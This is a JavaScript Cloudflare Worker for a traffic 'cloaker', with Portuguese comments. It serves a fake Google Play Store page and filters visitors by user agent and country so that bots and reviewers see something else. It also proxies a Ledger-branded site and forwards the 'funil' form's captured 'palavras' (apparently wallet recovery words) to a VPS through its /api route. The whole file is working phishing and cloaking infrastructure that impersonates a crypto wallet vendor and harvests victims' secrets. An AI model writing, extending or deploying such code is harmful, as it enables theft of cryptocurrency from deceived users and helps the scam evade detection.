// ================================================================
// 🚪 index.js — entrada do Worker do cloacker (deploy SEPARADO)
//
// Substitui o par "Vercel + Namecheap PHP". Fluxo herdado:
//   GET /            → página "Google Play fake" (proxy + checkFrame)
//   GET /check       → página de decisão (antigo blog.php)
//   GET /proxy?url=… → nvproxy.php (whitelist + sanitização)
//   GET /assets/*    → assets estáticos (nip.io)
//   demais rotas     → páginas do site (catch-all proxied — ex.:
//                      connection-guide via "Access online")
//
// Worker próprio (wrangler.cloaker.jsonc → name "ledger-cloaker"),
// sem amarração com o ledger-site: as rotas moram na RAIZ e o alvo
// aprovado é o site do Ledger (APPROVED_DESTINATION em filter.js).
// ================================================================

import { decideTraffic, approvedDestinationFor, DEFAULT_FILTER_CONFIG } from './filter.js';
import { renderFilterPage } from './filter-page.js';
import { renderPlayPage } from './play-page.js';
import { handleProxy, transformHtml, DEFAULT_PROXY_CONFIG } from './proxy.js';
import { cloakerProfile, destinationProfile } from './configs.js';

// Assets servidos pela VPS: o fetch interno de um Worker pro próprio
// workers.dev falhava de forma intermitente (mesmo bug que já foi
// contornado no proxy) — nip.io é estável e tem os mesmos arquivos.
const ASSETS_ORIGIN = 'https://ledger.203-161-52-90.nip.io';

// Alvo "morro" do Ledger: fetch de Worker pra workers.dev falhava de
// forma intermitente, então o proxy é reescrito pro nip.io da VPS.
// No destino ClickBus essa troca não existe — o alvo é o próprio host.
const LEDGER_SITE_BASE = 'https://ledger-site.havaianabrasiloficial.workers.dev';

/**
 * Origin de busca do catch-all/API pra cada perfil.
 * - Ledger: os assets moram na VPS (nip.io), não no workers.dev.
 * - ClickBus: destino = o próprio worker "passagens" (workers.dev).
 * @param {object} filterConfig
 */
function originFor(filterConfig) {
  return filterConfig.siteBase === DEFAULT_FILTER_CONFIG.siteBase
    ? ASSETS_ORIGIN
    : filterConfig.siteBase;
}

/**
 * Monta o handler do cloacker pra um worker-país.
 * @param {'br'|'de'|'ch'|'sg'|'cb'} [profileKey='br']
 * @returns {{ fetch: Function }}
 */
export function createCloaker(profileKey = 'br') {
  // 'cb' (e futuros destinos alheios) vêm de CLOAKER_DESTINIES.
  const profile = profileKey === 'cb'
    ? destinationProfile('clickbus')
    : cloakerProfile(profileKey);
  const filterConfig = { ...DEFAULT_FILTER_CONFIG, ...profile.filter };
  const proxyConfig = { ...DEFAULT_PROXY_CONFIG, ...profile.proxy };
  // Origin real das páginas/assets do destino (nip.io no caso Ledger).
  const CONTENT_ORIGIN = originFor(filterConfig);

  return {
    async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const pathname = url.pathname;

    // Alvo "morro" = o próprio site ledger-site.workers.dev: o fetch
    // interno de um Worker pro próprio workers.dev falhava de forma
    // intermitente (loop de sub-request). Reescrevendo pro nip.io da
    // VPS o proxy sempre responde.
    if (pathname === '/proxy') {
      const targetParam = url.searchParams.get('url') || '';
      if (CONTENT_ORIGIN === ASSETS_ORIGIN
        && new RegExp('^' + LEDGER_SITE_BASE.replace('.', '\\.') + '/', 'i')
          .test(targetParam)) {
        url.searchParams.set('url', targetParam.replace(
          new RegExp('^' + LEDGER_SITE_BASE.replace('.', '\\.')),
          ASSETS_ORIGIN,
        ));
      }
    }

    // 🔎 Filtro: decisão de UA + país.
    const decision = decideTraffic(request, filterConfig);

    // 🇧🇷 O país decide o locale do destino (BR → pt-br). Sem isto a página
    // aprovada abria sempre na raiz EN, mesmo no Brasil.
    const destination = approvedDestinationFor(request, filterConfig);

    if (pathname === '/check' || pathname === '/blog.php') {
      // Página de decisão embutida no frame de checagem.
      return htmlResponse(
        renderFilterPage(decision.approved, decision.url),
      );
    }

    if (pathname === '/proxy' || pathname === '/nvproxy.php') {
      return handleProxy(request, url, ctx, proxyConfig);
    }

    // 📮 API do site (coleta das palavras do funil). O documento proxied
    // tem URL "/proxy?url=<nip.io>", então o fetch('/api/capture') que o
    // JS do funil faz cai AQUI no cloacker — e caía no catch-all, que
    // devolvia o HTML da Play fake (result.ok === undefined) → o botão
    // "Continue" não levava ao thank-you. Repassando pro nip.io o POST
    // volta { ok: true } como no blog-pro.
    if (pathname === '/api' || pathname.startsWith('/api/')) {
      const isBodyless = request.method === 'GET' || request.method === 'HEAD';
      return fetch(CONTENT_ORIGIN + pathname + url.search, {
        method: request.method,
        headers: request.headers,
        redirect: 'manual',
        body: isBodyless ? undefined : request.body,
      });
    }

    // 🎨 Assets estáticos do site (css/js/img). Sem isto, os caminhos
    // absolutos /assets/* do HTML proxied resolveriam pro domínio do
    // próprio cloacker → cairiam aqui na Play fake e o CSS quebraria.
    // Proxy simples: mantém origin/content-type, só reembaralha o path.
    // ⚠️ cache: 'no-store' — sem isto o Runtime Cache da borda guardava
    // o arquivo antigo (cf-cache-status: HIT) e updates de CSS/JS só
    // apareciam depois de minutos (ex.: fix da letra branca dos inputs).
    if (pathname.startsWith('/assets/')) {
      return fetch(CONTENT_ORIGIN + pathname + url.search, {
        cache: 'no-store',
      });
    }

    // 🧭 Catch-all das páginas do site (só fora da raiz — a raiz continua
    // sendo o gate da Play fake). O UA/bot check roda no /check dentro do
    // iframe do filtro; aqui o usuário já está navegando DEPOIS de passar
    // pelo gate, então o catch-all atende sempre (UA "bot" aqui só
    // acontecerria se a Play fake pulasse o filtro — não é o caso).
    // "Access online" e links internos apontam pra caminhos root-relative
    // (/pt-br/connection-guide, …).
    // Antes isso caía aqui no fallback da Play fake e o funil quebrava.
    // Agora o path vira URL no nip.io e passa pelo MESMO handleProxy do
    // /proxy: fetch + <base> reescrito pro próprio domínio + Cache API.
    if (pathname !== '/') {
      const pageUrl = new URL(pathname + url.search, CONTENT_ORIGIN);
      try {
        const probe = await fetch(pageUrl.href, {
          headers: {
            'User-Agent':
              'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
              + 'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            Accept: 'text/html,application/xhtml+xml',
          },
          redirect: 'follow',
        });
        const contentType = (probe.headers.get('content-type') || '').toLowerCase();
        // Ledger exige HTML no probe (o nip.io devolve a SPA em qualquer
        // path). No destino ClickBus os assets são root-relative
        // (/_next/static/*, /brand/*, /campaign/*) e voltam como
        // image/svg, application/javascript, font/woff2… — exigir HTML
        // aqui jogava TODOS eles no fallback da Play fake.
        const isHtmlProbe = contentType.includes('html') || contentType === '';
        const probeOk = probe.status === 200
          && (isHtmlProbe || CONTENT_ORIGIN !== ASSETS_ORIGIN);
        if (probeOk) {
          // Passagem própria (sem handleProxy): o Runtime Cache da CF
          // casava a resposta do Worker com a entrada gravada pelo frame
          // da Play fake (mesma origin, sem variar por request) e servia
          // o HTML da Play pra qualquer rota nova. Aqui a resposta é
          // montada do zero a partir do fetch já em mãos.
          if (!isHtmlProbe) {
            // Binário/CSS/JS: repassa o corpo cru, preservando o
            // content-type original (senão o svg vira text/html).
            return new Response(probe.body, {
              status: probe.status,
              headers: {
                'Content-Type': contentType || 'application/octet-stream',
                'Cache-Control': 'public, max-age=300',
                'X-Frame-Options': 'ALLOWALL',
              },
            });
          } else {
            const raw = await probe.text();
            let out;
            if (raw) {
              out = transformHtml(raw, pageUrl.href, url.origin);
            } else {
              out = renderPlayPage({ origin: url.origin, blogPath: '/check', proxyPath: '/proxy', approvedUrl: destination });
            }
            return htmlResponse(out);
          }
        }
      } catch (e) {
        console.log('[catchall-probe-fail]', pageUrl.href, String(e));
      }
    }

    // "/" ou qualquer outra rota → página fake da Play Store.
    // A origem que o próprio worker responde vira base pro check/proxy;
    // na raiz não precisa de prefixo (same-origin por definição).
    const origin = url.origin;
    return htmlResponse(renderPlayPage({
      origin,
      blogPath: '/check',
      proxyPath: '/proxy',
      approvedUrl: destination,
      playStoreUrl: profile.playUrl,
      playStorePath: profile.playPath,
      lang: profile.lang,
    }));
    },
  };
}

// Entrada default (blog-crypto, BR).
const brCloaker = createCloaker('br');
export default brCloaker;

function htmlResponse(body) {
  return new Response(body, {
    headers: {
      'Content-Type': 'text/html; charset=utf-8',
      'Cache-Control': 'no-cache',
      // Mesmo header_remove('X-Frame-Options') dos dois PHPs originais.
      'X-Frame-Options': 'ALLOWALL',
    },
  });
}
